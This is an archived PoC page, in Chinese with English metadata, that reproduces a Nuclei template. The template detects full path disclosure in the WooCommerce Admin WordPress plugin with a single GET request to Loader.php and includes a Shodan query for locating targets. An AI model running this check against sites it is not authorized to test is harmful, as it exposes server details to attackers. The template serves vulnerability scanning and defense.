---
title: 'wp-woocommerce-admin-fpd: WordPress Plugin WooCommerce Admin (woocommerce-admin) Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WooCommerce Admin
published: '2025-12-12'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-woocommerce-admin-fpd.yaml
biupoc_url: https://poc.biu.life/ti/9RzH2VEdieVbRrN9-6HUweD2V7QFVJC3-xU99CItJunWTThb7gKi4ernSBoIkR9ZzUSEvcW3zmM8iCMvduSZDvkSRGKy25a7es73nSix3YVADTVax5UUKB9Uq4Vp9HO5IrIJVv8l
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-woocommerce-admin-fpd.yaml
---

# wp-woocommerce-admin-fpd: WordPress Plugin WooCommerce Admin (woocommerce-admin) Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9RzH2VEdieVbRrN9-6HUweD2V7QFVJC3-xU99CItJunWTThb7gKi4ernSBoIkR9ZzUSEvcW3zmM8iCMvduSZDvkSRGKy25a7es73nSix3YVADTVax5UUKB9Uq4Vp9HO5IrIJVv8l) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WooCommerce Admin
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

WordPress Plugin WooCommerce Admin plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-woocommerce-admin-fpd

info:
  name: WordPress Plugin WooCommerce Admin (woocommerce-admin) Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin WooCommerce Admin plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/woocommerce-admin/
  metadata:
    max-request: 1
    verified: false
    shodan-query: html:"/plugins/woocommerce-admin"
  tags: debug,wordpress,fpd,woocommerce-admin,wp-plugin,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/woocommerce-admin/src/Loader.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/woocommerce-admin/src/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 4b0a00483046022100c2b15bb942e25cafc69ab20d08457001a8f2e82830c91b5c07b7ae7fb172579e02210090b66a464c55e4a6589a23244cee9b91ce556da33186fc4e04ee7bacb52e29c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-woocommerce-admin-fpd-wordpress-plugin-woocommerce-admin-woocommerce-admin-full-path-di.yaml`](../../pocs/2025/2025_wp-woocommerce-admin-fpd-wordpress-plugin-woocommerce-admin-woocommerce-admin-full-path-di.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-woocommerce-admin-fpd.yaml
